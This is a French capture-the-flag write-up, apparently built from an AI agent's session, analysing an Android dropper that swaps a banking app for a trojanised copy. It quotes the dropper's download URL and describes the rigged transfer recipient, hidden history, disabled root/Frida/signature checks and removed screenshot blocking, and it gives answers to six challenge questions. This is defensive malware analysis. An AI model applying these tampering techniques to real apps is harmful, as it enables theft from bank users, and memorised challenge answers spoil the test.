# Writeup — HTB Bank

**Catégorie :** mobile (Android)
**Cible :** APK (dropper `htb.blacowhait.dropper` + banque modifiée `htb.blacowhait.htbbank`)
**Flag :** challenge à questions — pas de flag `HTB{...}`. **6 questions, 6 réponses finales** (aucune invalidée — voir [Flag](#flag)).

---

## Résumé

L'utilisateur voulait contacter le « service client » de l'application **HTB Bank**. Il a installé
une appli trouvée en ligne censée transmettre sa réclamation. Après avoir déposé une plainte,
cette appli a demandé des permissions et, depuis, HTB Bank se comportait bizarrement — en
particulier **les captures d'écran étaient devenues possibles** alors qu'elles étaient bloquées avant.

L'appli « service client » est en réalité un **dropper** : quand la vraie HTB Bank est présente, il
la **désinstalle** puis **télécharge et installe une version modifiée** de HTB Bank. Cette version
piégée :

- envoie tous les virements vers le compte de l'attaquant,
- masque l'historique des transactions,
- neutralise toutes les protections (root/emulator/Frida/signature),
- retire le blocage anti-capture d'écran (`FLAG_SECURE`), ce qui explique le symptôme observé.

Le dump forensique fourni (image `/data`, `/storage`, sources décompilées) permet de tout prouver
par analyse statique, sans exécuter l'application.

---

## Reconnaissance (APK, décompilation)

Matériel analysé dans `/home/felix/Downloads/ctf/htb_bank/` :

- `data/app/…/htb.blacowhait.dropper-…/base.apk` — le dropper installé.
- `data/app/…/htb.blacowhait.htbbank-…/base.apk` — la banque installée (donc la version piégée).
- `storage/emulated/0/Android/data/htb.blacowhait.dropper/files/HTBBank.apk` — l'APK téléchargé par le dropper.
- `dropper/`, `bank_modded/` — sources décompilées (jadx) des deux APK.
- `bank_lines/` + `dump_lines.py` + `lines_dump.txt` — même code que `bank_modded`, mais annoté avec les
  **numéros de ligne** extraits du `debug_info` des `.dex` (androguard). Sert à repérer les éditions
  « en place » par les **trous** dans la numérotation des lignes.

Outils employés au fil de l'investigation (reconstitués depuis le transcript) : **jadx** (décompilation),
**androguard** (parsing dex + débug line numbers), **apksigner**, **aapt**, **unzip**, **md5sum**.
Frida est très présent dans l'appli (détecteurs) mais sert ici de cible d'analyse, pas d'exploitation.

### Le dropper

`dropper/sources/htb/blacowhait/dropper/MainActivity.java` révèle tout le scénario malveillant :

```java
private static final String DOWNLOAD_FILE_NAME = "HTBBank.apk";
private static final String DOWNLOAD_URL = "http://3123acbde.blacowhait.htb/HTBBank.apk";
```

- Au démarrage il énumère les paquets installés et lève un drapeau si `htb.blacowhait.htbbank` est présent
  (appli non-système) :
  `packageName.equals("htb.blacowhait.htbbank")` → `this.target = true;`.
- À la validation de la plainte, il affiche *« This is known issue! … Self-uninstall and
  Self-download-and-install the newest update! »* puis lance
  `Intent("android.intent.action.DELETE")` sur `package:htb.blacowhait.htbbank` (désinstallation),
  et après le retour (`requestCode == 1111`) enchaîne `startFlow()` → téléchargement OkHttp de
  `DOWNLOAD_URL` → installation via `FileProvider` + `Intent VIEW` MIME `application/vnd.android.package-archive`.

### Preuve que la banque installée est bien la version piégée (MD5)

```
dropper base.apk                       : 8a8dbc7b8ec654e6e9a13ec0bcab4bca
HTBBank.apk (téléchargé par le dropper): 4e67e05308702513a7bcc744dfb6a051
banque installée  base.apk            : 4e67e05308702513a7bcc744dfb6a051
```

L'APK téléchargé par le dropper et l'APK réellement installé ont **le même MD5** → la banque présente
sur le téléphone est bien la copie modifiée distribuée par le dropper.

---

## Vulnérabilité

Il n'y a pas d'« original propre » de HTB Bank dans le dump : impossible de differ contre une version
saine. La compromission est donc démontrée par trois canaux convergents :

1. **Signature incohérente.** Le code attend l'empreinte
   `82ec2871ae3c1efccfa7d3eae113852460734bbcf4551932dafb31b79bd7ee2d`
   (codée en dur dans `Protector.check`), mais l'APK est signé avec un certificat **« Android Debug »**
   d'empreinte `1e08a903aef9c3a721510b64ec764d01d3d094eb954161b62544ea8f187b5953` → repackagé par un tiers.

2. **Logique qui se contredit elle-même** (contrôles collectés puis jetés, voir ci-dessous).

3. **Trous dans les numéros de ligne** du `debug_info` (reconstitués via `dump_lines.py`) là où des lignes
   source ont été retirées — notamment l'appel `FLAG_SECURE`.

---

## Exploitation (modifications apportées par l'attaquant)

Analyse des classes dans `bank_modded/sources/htb/blacowhait/htbbank/` :

| Classe | Modification | Effet |
|---|---|---|
| `ui/TransferActivity` | ligne 50 : `api.transfer(new TransferRequest("malicioususer", amount, pin))` au lieu d'utiliser `etTo`. | Le destinataire saisi est ignoré : **tout virement part vers `malicioususer`**. |
| `ui/TransactionsActivity` | `onResponse` affiche toujours *« API currently down… »* / *« Failed to load transactions »* et ne remplit jamais la liste. | **Historique masqué** : la victime ne voit pas les virements détournés. |
| `Protector` | `check()` calcule toutes les `reasons` (emulator/root/Frida/signature) puis fait `return new ArrayList();` au lieu de `return reasons;`. | **Toutes les protections neutralisées** : `isCompromised()` renvoie toujours `false`. |
| `SignatureChecker` | `isSignatureValid()` se termine par `return true;` (l.86) au lieu de `return false;` après l'absence de correspondance. | **Vérification de signature toujours positive.** |
| `FridaPortProbe` | `checkOpenPortsSync()` trouve bien les ports ouverts puis fait `return new ArrayList();`. | **Sonde de port Frida désactivée** (le chemin qui ne passe pas par `Protector`). |
| `ui/BaseActivity` | `onCreate` ne pose plus `getWindow().addFlags(FLAG_SECURE / 8192)` — seul `UnsafeDeviceActivity` le conserve ; trou de numérotation ~l.41-43. | **Blocage anti-capture retiré** → l'utilisateur peut faire des screenshots (le symptôme signalé). |

Pas de patch/repackage à produire ici : l'exploitation est celle de l'attaquant. Le travail consiste à
**reverser l'APK repackagé** pour identifier chaque altération.

Remarque (incertitude honnête) : `BaseActivity` pour la question 6 repose sur une **inférence** (parent de
tous les écrans + trou de numérotation cohérent avec le bloc `FLAG_SECURE` survivant dans
`UnsafeDeviceActivity`). `FridaDetector.findFridaIndicators()` est, lui, **identique** à la référence
(`return reasons;` l.156) — il n'a pas été neutralisé dans ce chemin.

---

## Flag

Challenge sans flag `HTB{...}` — **6 questions, 6 réponses finales** (la session a reçu les six
énoncés d'un bloc puis produit les six réponses ; aucune réponse n'a été invalidée, aucune validation
supplémentaire n'est consignée dans le transcript). Énoncés exacts et réponses :

| # | Question (énoncé exact) | Réponse validée | Méthode |
|---|---|---|---|
| 1 | `what package name of dropper app?` | `htb.blacowhait.dropper` | Attribut `package` du manifeste du dropper (`dropper/resources/AndroidManifest.xml`, jadx). |
| 2 | `What package name does the dropper look for?` | `htb.blacowhait.htbbank` | `MainActivity.java` l.50 : `packageName.equals("htb.blacowhait.htbbank")` dans l'énumération des paquets installés. |
| 3 | `What is the download URL of the modded APK?` | `http://3123acbde.blacowhait.htb/HTBBank.apk` | Constante `DOWNLOAD_URL` de `MainActivity.java` (l.30), utilisée par `startFlow()`. |
| 4 | `Provide the MD5 sum of the dropper and modded APK (separate it using ';', ex. 23321afd...;213789fdba...).` | `8a8dbc7b8ec654e6e9a13ec0bcab4bca;4e67e05308702513a7bcc744dfb6a051` | `md5sum` du `base.apk` du dropper et du `HTBBank.apk` téléchargé ; ce dernier a le même MD5 que l'APK installé. |
| 5 | `Attacker modify some business logic so victim account will got drained, find account he used on it.` | `malicioususer` | `TransferActivity.doTransfer()` : `new TransferRequest("malicioususer", amount, pin)` — le destinataire saisi (`etTo`) est ignoré. |
| 6 | `Attacker modified some logic and all protection even removed some, list all java class who got impacted (alphabetical order and separate it with ';', ex. MainActivity;WithdrawActivity;..)?` | `BaseActivity;FridaPortProbe;Protector;SignatureChecker;TransactionsActivity;TransferActivity` | Analyse statique de `bank_modded` + trous de numérotation dex (androguard / `dump_lines.py`) : éditions in place dans 6 classes, triées par ordre alphabétique. |

Notes :

- **Q6** : l'agent proposait, en cas de refus, d'ajouter `FridaDetector` ou de remplacer `BaseActivity`
  par `DashboardActivity;LoginActivity;TransferActivity`. La réponse finale retenue est celle du tableau ;
  `BaseActivity` reste une **inférence** (parent commun des écrans, trou de numérotation l.41-43 cohérent
  avec le bloc `FLAG_SECURE` survivant dans `UnsafeDeviceActivity`).
- **Validation** : le transcript ne contient aucune réponse « c'est pas ça / toujours pas » ; les six
  réponses ci-dessus sont les réponses finales de la session, aucune n'a été invalidée.

---

## Fichiers clés

- `/home/felix/Downloads/ctf/htb_bank/dropper/sources/htb/blacowhait/dropper/MainActivity.java` — dropper (Q1-Q3).
- `/home/felix/Downloads/ctf/htb_bank/data/app/~~KL3HKnDC_GWvMIFG7HXk2A==/htb.blacowhait.dropper-YYXBEgBIQg8PMiEI8XcDCA==/base.apk` — APK dropper (MD5 Q4).
- `/home/felix/Downloads/ctf/htb_bank/storage/emulated/0/Android/data/htb.blacowhait.dropper/files/HTBBank.apk` — APK modifié téléchargé (MD5 Q4).
- `/home/felix/Downloads/ctf/htb_bank/data/app/~~V2FXJjxYxMt6HFfjW3v0HA==/htb.blacowhait.htbbank-6yNhb4_hahP1sywVArRuDQ==/base.apk` — banque installée = version piégée.
- `/home/felix/Downloads/ctf/htb_bank/bank_modded/sources/htb/blacowhait/htbbank/ui/TransferActivity.java` — Q5 (`malicioususer`).
- `/home/felix/Downloads/ctf/htb_bank/bank_modded/sources/htb/blacowhait/htbbank/Protector.java` — protections neutralisées + empreinte attendue `82ec2871…`.
- `/home/felix/Downloads/ctf/htb_bank/bank_modded/sources/htb/blacowhait/htbbank/SignatureChecker.java` — `return true` forcé.
- `/home/felix/Downloads/ctf/htb_bank/bank_modded/sources/htb/blacowhait/htbbank/FridaPortProbe.java` — sonde Frida désactivée.
- `/home/felix/Downloads/ctf/htb_bank/bank_modded/sources/htb/blacowhait/htbbank/ui/TransactionsActivity.java` — historique masqué.
- `/home/felix/Downloads/ctf/htb_bank/bank_modded/sources/htb/blacowhait/htbbank/ui/BaseActivity.java` — `FLAG_SECURE` retiré.
- `/home/felix/Downloads/ctf/htb_bank/dump_lines.py` + `/home/felix/Downloads/ctf/htb_bank/lines_dump.txt` — numéros de ligne dex pour repérer les éditions en place.
